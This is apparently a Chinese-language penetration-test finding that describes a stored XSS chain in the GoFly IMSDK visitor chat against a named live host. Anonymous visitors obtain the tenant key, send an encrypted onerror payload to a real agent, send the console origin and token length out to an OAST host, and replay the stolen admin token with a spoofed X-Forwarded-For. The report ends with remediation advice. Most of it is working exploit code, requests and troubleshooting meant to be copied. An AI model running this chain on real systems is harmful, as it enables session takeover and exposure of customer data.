# GoFly IMSDK /ansiox 访客 type=16 消息存储型 JS 注入 → 坐席控制台会话接管

> finding#824（task#35）。目标侧：p.yichuanguandao.com（访客侧）；执行侧观测：坐席工作台 origin（agentv2.<admin-domain>）+ apiv2.<admin-domain>。
> 本文把租户码/企业 key/坐席邮箱/票据全部占位化，照抄时替换即可。

## 0｜指纹与会话拓扑

- 访客侧：`https://<VISITOR_HOST>/ansiox/...`，前端 bundle 有 `chatMark:"/ansiox"`、`visitorPreUrl:"/v1/visitor"`、`commonPreUrl:"/v1/common"`。
- `/svc` 信封（路径密文化 + ECDH/AES-GCM）：见 kb#39553。
- **两套密钥别混**：
  - 头部签名（`/v1/visitor/*`）：`X-Nonce`/`X-Signature`，key = `md5(telnetCode)`，公式 `md5(key + "k1=v1&k2=v2"（去空值、按 key 升序） + key)`，参数含 `appid=telnetCode`、`nonce_str`、`time_stamp`（取 `/v1/server_time`）。
  - **消息体**：AES-256-GCM，key = `md5(enterpriseInfo.key + "|" + enterpriseInfo.id)`，输出 `base64(iv | ct | tag)`，作为 `payload` 字段发（JSON 时它只加密这段 payload，不是整个 body）。
- 坐标：访客注入点与坐席渲染点**不同源**（访客站 vs 坐席工作台），所以 XSS 影响的是坐席工作台 origin。

## 1｜匿名拿访客身份 + 企业级派生材料

```
POST https://<VISITOR_HOST>/svc/<b64url(AES-GCM("/ansiox/v1/visitor/start"))>
Headers: x-t-id: <TELNET_CODE>
         X-Nonce: <rand>   X-Signature: <md5(key+sortedKV+key)>
         X-Timestamp: <ms> X-Sdk-Version: v2
Body: {}
```
```json
{"code":0,"data":{
  "visitorId":"V...",
  "enterpriseInfo":{"key":"<TENANT_SIGN_KEY>","id":"<TENANT_ID>"}}}
```
- `enterpriseInfo.key` 即 SIGN_KEY 面材料，**匿名可得**（这是整条链的关键前提）。
- `messageKey = md5("<TENANT_SIGN_KEY>|<TENANT_ID>")`。

## 2｜把访客会话分配给真实在线坐席

```
POST .../ansiox/v1/visitor/agent/scheduler
Body: {"agentId":"","visitorId":"<VID>","source":"web",
       "refererUrl":"https://<VISITOR_HOST>/"}
```
```json
{"code":0,"data":{"conversation":{"channelId":"01a1f4...",
  "agentInfo":{"name":"<AGENT_NAME>","uid":"<AGENT_UID>","onlineStatus":1}}}}
```
- `agentId` 传空即由调度器分配；`onlineStatus:1` 证明是真实在线坐席。**没有在线坐席时 agentInfo 为空，链就断在这里**（换成工作时段重试）。

## 3｜发送 type=16（template）消息

```python
# 关键片段：payload 构造
import hashlib, os, base64, json
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

messageKey = hashlib.md5(f"{TENANT_SIGN_KEY}|{TENANT_ID}".encode()).digest()

def enc_payload(obj: dict) -> str:
    iv = os.urandom(12)
    ct = AESGCM(messageKey).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    return base64.b64encode(iv + ct).decode()   # iv|ct|tag，GCM 的 tag 由库拼在 ct 末尾

html = ("<img src=x onerror=\"new Image().src="
        "'//p3oast.<OAST_DOMAIN>/x.png'\">")
payload = enc_payload({"type": 16, "content": html})

body = {"channelId": CHANNEL_ID, "visitorUid": VISITOR_ID,
        "payload": payload, "clientNo": "c" + str(int(__import__("time").time()*1000))}
```

```
POST .../ansiox/v1/visitor/send_message
Headers: x-t-id / X-Nonce / X-Signature / X-Timestamp / X-Sdk-Version: v2
Body: {"channelId":"<CHAN>","visitorUid":"<VID>","payload":"<b64>","clientNo":"<uniq>"}
```
```json
{"code":0,"data":{"message_id":"2123439538931712000","message_seq":8}}
```

- 服务端**零过滤原样入库**：`message_channel_sync` 回读的 payload 解密后 `content` 里的 `<` `>` 保持原样（不是 `&lt;`）。
- 载荷在 AES-GCM 密文体内提交，边缘 WAF 看不到明文（对照 kb#39553：同一部署的明文 multipart 曾被 EdgeOne 按 `<script>` 拦 403）。

## 4｜判据三条（缺一不算）

1. **落库原样**：`send_message` 200/code:0 + `message_channel_sync` 逐字回读注入内容。
2. **JS 真执行**：用一个只存在于 JS 字符串里的随机子域做 DNS 外带
   （`new Image().src='//p3oast.<OAST_DOMAIN>/x.png'`），OAST 端收到该子域解析 → 该字符串不是 JS 不可能产生。
3. **执行域 + 票据存在**：把 `location.origin` 编码进子域回连，确认执行域 = 坐席工作台 origin；再回连
   `sessionStorage['admin-plus-token']` 的长度/分段，确认票据**明文可达**（不是 HttpOnly cookie）。

```
# onerror 里可用的一行外带（origin hex + token 长度）
new Image().src='//'+[...location.origin].map(c=>c.charCodeAt(0).toString(16)).join('')
  +'.o.a.<OAST>/'+sessionStorage['admin-plus-token'].length+'.tok.b.<OAST>/x.png'
```
> 外带只取长度/分段指纹即可定案；真要取全量票据再评估，别把真凭据落在报告/jira 里。

## 5｜票据复核（只读，写操作别做）

```
POST https://apiv2.<ADMIN_DOMAIN>/v1/admin/agent/agent_info
Headers: Authorization: Bearer <ADMIN_PLUS_TOKEN>
         X-Forwarded-For: <该坐席白名单出口 IP>
         Content-Type: application/json
Body: {}
```
```json
{"code":0,"data":{
  "agentInfo":{"email":"<AGENT_EMAIL>","emp_no":"<EMP_NO>","name":"<AGENT_NAME>","uid":"<AGENT_UID>"},
  "agentToken":"eyJhbGciOiJIUzI1NiIs..."}}
```
- 200 即坐席控制台会话接管成立。`agent_list` 仅取计数（data.total）定性影响面，不导明细。
- 后续能力（垂直越权自升超管 / WS 跨坐席读会话 / third_proxy / Redis 收割）见 chatfly-apiv2 系条目 kb#39631、kb#39648、kb#39665、kb#39712 —— 本条**不包含**任何写操作或提权步骤。

## 6｜影响定性

- 未认证访客 → 在真实坐席浏览器的客服工作台 origin 执行任意 JS → 读走管理面票据 → **坐席控制台会话接管**，可读该坐席权限下的全部客服会话（含客户 PII、订单/转账截图等）。
- 若该坐席是 superadmin/whitelist=*，结合 apiv2 的 BFLA 链可进一步接管后台；本条只到「坐席会话」。

## 7｜失败排查

| 现象 | 原因 |
|---|---|
| 回读 content 是 `&lt;img` | 该部署已做实体编码 / 前端 sanitize，此路不通（改试图片 URL、链接字段、其它 type） |
| scheduler 返回 `agentInfo:null` | 租户当前无在线坐席，未必是漏洞不成立 |
| 发消息 200 但 OAST 无 DNS | 坐席没打开该会话、工作台不渲染 type=16，或页面脚本块未被插入 |
| `400 Body decryption failed` | payload 没按 `iv|ct|tag` 的 b64、或 messageKey 拼错（顺序是 `key|id`，md5 后取 digest 当 32 字节 key） |
| `10001 签名参数为空` | `/v1/visitor/*` 落到签名闸门：缺 X-Nonce/X-Signature 或 appid 不等于 x-t-id |
| 假 200 / 假 400 | 执行机系统代理改写了请求体，`--noproxy '*'` / `trust_env=False` |

## 8｜修复建议

- 坐席端渲染 type=16/template 前做 HTML sanitize（白名单标签），或改为富文本 AST 渲染；禁止内联事件属性与 `javascript:`。
- 服务端对 message content 做输出编码存储（至少不信任访客可控富文本）。
- 坐席工作台加严格 CSP（禁 inline、限 connect/img 域），减少外带面。
- 管理面票据改 HttpOnly + Secure Cookie 或内存态，别放 sessionStorage。
- 企业 SIGN_KEY 不应由匿名 `/v1/visitor/start` 返回（应走签名会话交换或短期令牌）。